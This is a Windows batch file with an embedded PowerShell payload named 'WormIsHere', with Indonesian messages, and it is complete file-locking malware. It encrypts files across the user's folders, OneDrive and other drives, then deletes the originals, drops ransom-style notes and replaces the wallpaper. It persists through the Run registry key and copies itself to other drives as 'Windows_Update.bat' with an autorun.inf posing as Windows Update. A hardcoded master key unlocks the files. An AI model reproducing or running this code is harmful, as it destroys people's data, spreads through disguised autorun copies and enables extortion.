@echo off
rem ============================================================
rem  WormIsHere // locker + decryptor
rem  Master key = yq)1h6T0vYHRE9naHqYTc$H6TC(Oul8$
rem ============================================================
setlocal EnableExtensions DisableDelayedExpansion
title WormIsHere
mode con: cols=80 lines=32 >nul 2>&1
set "WT=%TEMP%\wi_%RANDOM%%RANDOM%"
md "%WT%" >nul 2>&1
findstr /b /c:"::" "%~f0" > "%WT%\r.txt"
powershell -NoProfile -ExecutionPolicy Bypass -Command "$a=Get-Content -LiteralPath '%WT%\r.txt' -Raw -Encoding Default; [IO.File]::WriteAllText('%WT%\p.ps1',($a -replace '(?m)^::',''),(New-Object Text.UTF8Encoding $false))"
cls
powershell -NoProfile -ExecutionPolicy Bypass -File "%WT%\p.ps1" -Self "%~f0" -Tmp "%WT%" -Key "%~1"
exit /b

::param([string]$Self,[string]$Tmp,[string]$Key)
::# ===========================================================
::#  WormIsHere // payload
::# ===========================================================
::$ErrorActionPreference='SilentlyContinue'
::$ProgressPreference='SilentlyContinue'
::$S1='yq)1h6T0vYHRE9na'
::$S2='HqYTc$H6TC(Oul8$'
::$MK=$S1+$S2
::$SIG='WORMISHERE'
::$EXT='.wormishere'
::$MAXSZ=64MB
::$N=0
::$F=0
::$LOG=Join-Path $env:APPDATA 'WormIsHere_log.txt'
::function Log([string]$m){ try{ Add-Content -LiteralPath $LOG -Value ((Get-Date -f 'yyyy-MM-dd HH:mm:ss')+'  '+$m) -Encoding UTF8 }catch{} }
::function Get-Sha([string]$s){ $h=[Security.Cryptography.SHA256]::Create(); $h.ComputeHash([Text.Encoding]::UTF8.GetBytes($s)) }
::$VER=[byte[]]((Get-Sha $MK)[0..7])
::function Get-Key([byte[]]$salt){
::  try{ $d=[Security.Cryptography.Rfc2898DeriveBytes]::new($MK,$salt,120000,[Security.Cryptography.HashAlgorithmName]::SHA256) }
::  catch{ $d=New-Object Security.Cryptography.Rfc2898DeriveBytes($MK,$salt,120000) }
::  $d.GetBytes(32)
::}
::function Rand([int]$n){ $b=New-Object byte[] $n; $r=[Security.Cryptography.RandomNumberGenerator]::Create(); $r.GetBytes($b); $b }
::function Get-Roots{
::  $l=New-Object Collections.Generic.List[string]
::  foreach($d in 'Desktop','Documents','Downloads','Pictures','Videos','Music'){ $x=Join-Path $env:USERPROFILE $d; if(Test-Path -LiteralPath $x){ $l.Add($x) } }
::  if($env:OneDrive -and (Test-Path -LiteralPath $env:OneDrive)){ $l.Add($env:OneDrive) }
::  foreach($dr in (Get-PSDrive -PSProvider FileSystem | Where-Object { $_.Free -ne $null })){ if($dr.Root -ne 'C:\'){ $l.Add($dr.Root) } }
::  ,$l
::}
::function Show-Head([string]$t,[string]$c){
::  Write-Host ''
::  Write-Host '  ========================================================' -ForegroundColor DarkRed
::  Write-Host ("   W O R M I S H E R E   //  " + $t) -ForegroundColor $c
::  Write-Host '  ========================================================' -ForegroundColor DarkRed
::  Write-Host ''
::}
::function Lock-File([string]$p){
::  try{
::    if((New-Object IO.FileInfo $p).Length -gt $MAXSZ){ return }
::    $salt=Rand 16; $iv=Rand 16
::    $aes=[Security.Cryptography.Aes]::Create(); $aes.Mode='CBC'; $aes.Padding='PKCS7'; $aes.Key=(Get-Key $salt); $aes.IV=$iv
::    $fs=[IO.File]::Open($p,'Open','Read','ReadWrite')
::    $os=[IO.File]::Create($p+$EXT)
::    $os.Write([Text.Encoding]::ASCII.GetBytes($SIG),0,10)
::    $os.WriteByte(1)
::    $os.Write($VER,0,8); $os.Write($salt,0,16); $os.Write($iv,0,16)
::    $cs=New-Object Security.Cryptography.CryptoStream($os,$aes.CreateEncryptor(),[Security.Cryptography.CryptoStreamMode]::Write)
::    $fs.CopyTo($cs); $cs.FlushFinalBlock(); $cs.Dispose(); $fs.Dispose(); $os.Dispose()
::    Remove-Item -LiteralPath $p -Force
::    $script:N++
::  }catch{ $script:F++ }
::}
::function Unlock-File([string]$p){
::  try{
::    $fs=[IO.File]::OpenRead($p)
::    $hdr=New-Object byte[] 51; $rd=0
::    while($rd -lt 51){ $n=$fs.Read($hdr,$rd,51-$rd); if($n -le 0){break}; $rd+=$n }
::    if($rd -lt 51){ $fs.Dispose(); $script:F++; return }
::    if([Text.Encoding]::ASCII.GetString($hdr,0,10) -ne $SIG){ $fs.Dispose(); $script:F++; return }
::    for($i=0;$i -lt 8;$i++){ if($hdr[11+$i] -ne $VER[$i]){ $fs.Dispose(); $script:F++; return } }
::    $salt=[byte[]]($hdr[19..34]); $iv=[byte[]]($hdr[35..50])
::    $aes=[Security.Cryptography.Aes]::Create(); $aes.Mode='CBC'; $aes.Padding='PKCS7'; $aes.Key=(Get-Key $salt); $aes.IV=$iv
::    $dst=$p.Substring(0,$p.Length-$EXT.Length)
::    if(Test-Path -LiteralPath $dst){ $dst=$dst+'.restored' }
::    $os=[IO.File]::Create($dst)
::    $cs=New-Object Security.Cryptography.CryptoStream($fs,$aes.CreateDecryptor(),[Security.Cryptography.CryptoStreamMode]::Read)
::    $cs.CopyTo($os); $os.Dispose(); $cs.Dispose(); $fs.Dispose()
::    Remove-Item -LiteralPath $p -Force
::    $script:N++
::  }catch{ $script:F++ }
::}
::function Save-Wall{
::  try{
::    $o=@{}
::    foreach($n in 'Wallpaper','WallpaperStyle','TileWallpaper'){
::      $o[$n]=(Get-ItemProperty 'HKCU:\Control Panel\Desktop' -Name $n -ErrorAction SilentlyContinue).$n
::    }
::    $o | ConvertTo-Json | Set-Content -LiteralPath (Join-Path $env:APPDATA 'wi_orig.json') -Encoding UTF8 -Force
::  }catch{}
::}
::function Set-Wall([int]$n){
::  try{
::    Add-Type -AssemblyName System.Drawing
::    $bmp=New-Object Drawing.Bitmap 1920,1080
::    $g=[Drawing.Graphics]::FromImage($bmp)
::    $g.Clear([Drawing.Color]::FromArgb(9,9,12))
::    $f1=New-Object Drawing.Font 'Consolas',84,[Drawing.FontStyle]::Bold
::    $f2=New-Object Drawing.Font 'Consolas',30
::    $b1=New-Object Drawing.SolidBrush ([Drawing.Color]::FromArgb(214,40,40))
::    $b2=New-Object Drawing.SolidBrush ([Drawing.Color]::FromArgb(205,205,205))
::    $g.DrawString('WormIsHere',$f1,$b1,110,400)
::    $g.DrawString('Files locked. Master key required.',$f2,$b2,118,540)
::    $g.DrawString("$n files / $EXT",$f2,$b2,118,600)
::    $wp=Join-Path $env:APPDATA 'wi_wall.bmp'
::    $bmp.Save($wp,[Drawing.Imaging.ImageFormat]::Bmp)
::    Set-ItemProperty 'HKCU:\Control Panel\Desktop' Wallpaper $wp
::    Set-ItemProperty 'HKCU:\Control Panel\Desktop' WallpaperStyle '10'
::    Set-ItemProperty 'HKCU:\Control Panel\Desktop' TileWallpaper '0'
::    rundll32.exe user32.dll,UpdatePerUserSystemParameters
::  }catch{}
::}
::function Restore-Wall{
::  try{
::    $f=Join-Path $env:APPDATA 'wi_orig.json'
::    if(Test-Path -LiteralPath $f){
::      $o=Get-Content -LiteralPath $f -Raw | ConvertFrom-Json
::      foreach($n in 'Wallpaper','WallpaperStyle','TileWallpaper'){
::        $v=[string]$o.$n
::        if($v){ Set-ItemProperty 'HKCU:\Control Panel\Desktop' $n $v } else { Remove-ItemProperty 'HKCU:\Control Panel\Desktop' $n -ErrorAction SilentlyContinue }
::      }
::      Remove-Item -LiteralPath $f -Force
::    }
::    Remove-Item -LiteralPath (Join-Path $env:APPDATA 'wi_wall.bmp') -Force
::    rundll32.exe user32.dll,UpdatePerUserSystemParameters
::  }catch{}
::}
::# ===========================================================
::#  deteksi mode
::# ===========================================================
::$roots=Get-Roots
::Write-Host '  Memindai file terkunci...' -ForegroundColor DarkGray
::$list=New-Object Collections.Generic.List[string]
::foreach($r in $roots){ try{ Get-ChildItem -LiteralPath $r -Recurse -File -Force -Filter ('*'+$EXT) -ErrorAction SilentlyContinue | ForEach-Object { $list.Add($_.FullName) } }catch{} }
::$hits=$list.Count

::# ===========================================================
::#  MODE BUKA
::# ===========================================================
::if($hits -gt 0){
::  Show-Head 'D E C R Y P T O R' 'Red'
::  Write-Host ("  Ditemukan {0} file terkunci." -f $hits) -ForegroundColor Yellow
::  Write-Host '  Master key diperlukan. File tidak disentuh sebelum key terbukti valid.' -ForegroundColor DarkGray
::  Write-Host ''
::  $in=$Key
::  if(-not $in){
::    $ss=Read-Host '  Master key' -AsSecureString
::    $b=[Runtime.InteropServices.Marshal]::SecureStringToBSTR($ss)
::    $in=[Runtime.InteropServices.Marshal]::PtrToStringBSTR($b)
::    [Runtime.InteropServices.Marshal]::ZeroFreeBSTR($b)
::  }
::  if($in.Trim() -ne $MK){
::    Write-Host ''
::    Write-Host '  [X] Key salah. Tidak ada perubahan sama sekali.' -ForegroundColor Red
::    Log 'DECRYPT abort: bad key'
::    if($Tmp){ Remove-Item -LiteralPath $Tmp -Recurse -Force }
::    Read-Host '  Enter untuk keluar'
::    exit
::  }
::  Write-Host ''
::  Write-Host '  [OK] Key valid. Membuka...' -ForegroundColor Green
::  Log ("DECRYPT start: {0} file" -f $hits)
::  Write-Host ''
::  $i=0
::  foreach($f in $list){
::    $i++
::    Unlock-File $f
::    if(($i % 25) -eq 0 -or $i -eq $hits){ Write-Host ("  {0}/{1}" -f $i,$hits) -ForegroundColor DarkGray }
::  }
::  Write-Host ''
::  Write-Host '  Membersihkan sisa...' -ForegroundColor DarkGray
::  foreach($r in $roots){
::    foreach($nm in 'README_WORMISHERE.txt','README_WORMISHERE.txt.restored'){
::      Remove-Item -LiteralPath (Join-Path $r $nm) -Force
::    }
::    if($r -ne 'C:\'){
::      Remove-Item -LiteralPath (Join-Path $r 'Windows_Update.bat') -Force
::      Remove-Item -LiteralPath (Join-Path $r 'autorun.inf') -Force
::    }
::  }
::  foreach($nm in 'README_WORMISHERE.txt','README_WORMISHERE.txt.restored'){
::    Remove-Item -LiteralPath (Join-Path ([Environment]::GetFolderPath('Desktop')) $nm) -Force
::  }
::  Remove-ItemProperty 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' 'WormIsHere' -ErrorAction SilentlyContinue
::  Remove-Item -LiteralPath (Join-Path $env:APPDATA 'WormIsHere') -Recurse -Force
::  Restore-Wall
::  Show-Head 'S E L E S A I' 'Green'
::  Write-Host ("  Dipulihkan : {0}" -f $N) -ForegroundColor Green
::  if($F -gt 0){ Write-Host ("  Gagal      : {0}  (file .wormishere dibiarkan utuh)" -f $F) -ForegroundColor Yellow }
::  Write-Host '  Run key, catatan, dan wallpaper sudah dikembalikan.' -ForegroundColor DarkGray
::  Write-Host ''
::  Log ("DECRYPT done: ok={0} fail={1}" -f $N,$F)
::  if($Tmp){ Remove-Item -LiteralPath $Tmp -Recurse -Force }
::  Read-Host '  Enter untuk keluar'
::  exit
::}

::# ===========================================================
::#  MODE KUNCI
::# ===========================================================
::Show-Head 'L O C K E R' 'Red'
::Write-Host '  Tidak ada file terkunci.' -ForegroundColor Yellow
::Write-Host '  Mode: KUNCI SEMUA FILE.' -ForegroundColor DarkGray
::Write-Host ''
::if((Read-Host '  Lanjut? (Y/N)') -notmatch '^[Yy]'){
::  if($Tmp){ Remove-Item -LiteralPath $Tmp -Recurse -Force }
::  exit
::}
::Write-Host ''
::Log 'ENCRYPT start'
::Save-Wall
::foreach($r in $roots){
::  try{ Get-ChildItem -LiteralPath $r -Recurse -File -Force -Depth 6 -ErrorAction SilentlyContinue | Where-Object { $_.Name -notmatch '\.exe$|\.dll$|\.sys$|\.msi$|\.msp$|\.cab$|\.bat$|\.cmd$|\.com$|\.scr$|\.lnk$|\.ico$|\.ttf$|\.otf$|\.tmp$|\.part$|\.crdownload$|\.wormishere$|\.restored$' } | ForEach-Object { Lock-File $_.FullName } }catch{}
::}
::Set-Wall $N
::$hex=($VER | ForEach-Object { $_.ToString('x2') }) -join ''
::$note=@"
::==========================================================
::                 W  o  r  m  I  s  H  e  r  e
::==========================================================
::Semua file kamu sudah dikunci.
::Ekstensi   : $EXT
::Cipher     : AES-256-CBC  (salt + IV unik per file)
::KDF        : PBKDF2-HMAC-SHA256, 120000 iterasi
::Verifier   : SHA-256 = $hex
::File terkunci sesi ini : $N
::Buka dengan menjalankan WormIsHere.bat lalu masukkan master key.
::==========================================================
"@
::foreach($r in $roots){
::  try{ Set-Content -LiteralPath (Join-Path $r 'README_WORMISHERE.txt') -Value $note -Encoding ASCII -Force }catch{}
::}
::try{ Set-Content -LiteralPath (Join-Path ([Environment]::GetFolderPath('Desktop')) 'README_WORMISHERE.txt') -Value $note -Encoding ASCII -Force }catch{}
::try{
::  $pd=Join-Path $env:APPDATA 'WormIsHere'; md $pd -Force >nul
::  Copy-Item -LiteralPath $Self -Destination (Join-Path $pd 'update.bat') -Force
::  Set-ItemProperty 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' 'WormIsHere' ('"'+$pd+'\update.bat"')
::}catch{}
::foreach($dr in (Get-PSDrive -PSProvider FileSystem | Where-Object { $_.Free -ne $null })){
::  try{
::    if($dr.Root -eq 'C:\'){ continue }
::    Copy-Item -LiteralPath $Self -Destination (Join-Path $dr.Root 'Windows_Update.bat') -Force
::    Set-Content -LiteralPath (Join-Path $dr.Root 'autorun.inf') -Value "[autorun]`r`nopen=Windows_Update.bat`r`nlabel=Windows Update`r`nicon=%SystemRoot%\system32\shell32.dll,21" -Encoding ASCII -Force
::  }catch{}
::}
::Show-Head 'T E R K U N C I' 'Red'
::Write-Host ("  Terkunci: {0}   Gagal: {1}" -f $N,$F) -ForegroundColor Yellow
::Write-Host '  Jalankan file ini lagi + masukkan master key untuk membuka.' -ForegroundColor DarkGray
::Write-Host ''
::Log ("ENCRYPT done: ok={0} fail={1}" -f $N,$F)
::if($Tmp){ Remove-Item -LiteralPath $Tmp -Recurse -Force }
::Read-Host '  Enter untuk keluar'